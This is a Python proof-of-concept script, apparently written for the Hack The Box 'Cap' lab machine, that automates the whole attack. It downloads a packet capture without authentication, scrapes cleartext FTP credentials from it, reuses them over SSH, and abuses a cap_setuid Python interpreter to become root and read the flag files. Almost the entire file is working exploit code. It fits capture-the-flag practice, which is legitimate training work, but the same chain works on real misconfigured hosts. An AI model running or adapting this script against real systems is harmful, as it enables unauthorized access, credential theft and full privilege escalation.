#!/usr/bin/env python3
"""Automated PoC for the HTB 'Cap' box.

Chain: unauthenticated pcap download -> FTP creds in cleartext -> SSH reuse
       -> cap_setuid on python3.8 -> root.

Flags are written to local files and NEVER printed to stdout.
Usage: python3 poc_cap.py [target_ip]
"""
import re
import sys
import urllib.request
from pathlib import Path

import paramiko

TARGET = sys.argv[1] if len(sys.argv) > 1 else "10.129.185.215"
OUT = Path(__file__).resolve().parent
PCAP_ID = 0


def fetch_pcap() -> bytes:
    url = f"http://{TARGET}/download/{PCAP_ID}"
    with urllib.request.urlopen(url, timeout=25) as r:
        data = r.read()
    (OUT / "poc_capture.pcap").write_bytes(data)
    print(f"[+] Retrieved {len(data)} bytes from {url}")
    return data


def extract_credentials(pcap: bytes) -> tuple[str, str]:
    text = pcap.decode("latin-1", errors="replace")
    user = re.search(r"USER\s+([A-Za-z0-9_.-]+)", text)
    password = re.search(r"PASS\s+([^\r\n\x00]+)", text)
    if not (user and password):
        raise SystemExit("[-] No FTP credentials found in capture")
    u, p = user.group(1), password.group(1).strip()
    print(f"[+] FTP credentials recovered: user={u} password=<redacted>")
    return u, p


def ssh_connect(user: str, password: str) -> paramiko.SSHClient:
    c = paramiko.SSHClient()
    c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    c.connect(TARGET, username=user, password=password, timeout=25,
              look_for_keys=False, allow_agent=False)
    print(f"[+] SSH authenticated as {user}")
    return c


def run(client: paramiko.SSHClient, command: str, timeout: int = 60) -> str:
    _, stdout, stderr = client.exec_command(command, timeout=timeout)
    out = stdout.read().decode(errors="replace")
    err = stderr.read().decode(errors="replace")
    if err.strip():
        print(f"    stderr: {err.strip()[:200]}")
    return out


def main() -> None:
    pcap = fetch_pcap()
    user, password = extract_credentials(pcap)
    client = ssh_connect(user, password)

    identity = run(client, "id").strip()
    print(f"[+] Foothold identity: {identity}")

    caps = run(client, "getcap -r / 2>/dev/null")
    abusable = [line for line in caps.splitlines() if "cap_setuid" in line]
    if not abusable:
        raise SystemExit("[-] No cap_setuid binary found")
    print(f"[+] Abusable capability found: {abusable[0].strip()}")
    interpreter = abusable[0].split("=")[0].strip()

    # Escalate: setuid(0), then stage flags where the low-priv user can read them.
    privesc = (
        f"{interpreter} -c 'import os; os.setuid(0); "
        "os.system(\"id > /tmp/poc_proof.txt; "
        "cat /root/root.txt > /tmp/poc_root.txt; chmod 644 /tmp/poc_*.txt\")'"
    )
    run(client, privesc, timeout=30)

    proof = run(client, "cat /tmp/poc_proof.txt").strip()
    print(f"[+] Privilege escalation proof: {proof}")
    if "uid=0" not in proof:
        raise SystemExit("[-] Escalation failed")

    user_flag = run(client, f"cat /home/{user}/user.txt").strip()
    root_flag = run(client, "cat /tmp/poc_root.txt").strip()
    (OUT / "poc_user_flag.txt").write_text(user_flag)
    (OUT / "poc_root_flag.txt").write_text(root_flag)

    for name, value in (("user", user_flag), ("root", root_flag)):
        print(f"[+] {name} flag captured: "
              f"{'valid 32-hex' if re.fullmatch(r'[0-9a-fA-F]{32}', value) else 'UNEXPECTED FORMAT'}"
              " -> written to local file (not printed)")
    print("[+] PoC complete: unauthenticated -> user -> root")
    client.close()


if __name__ == "__main__":
    main()
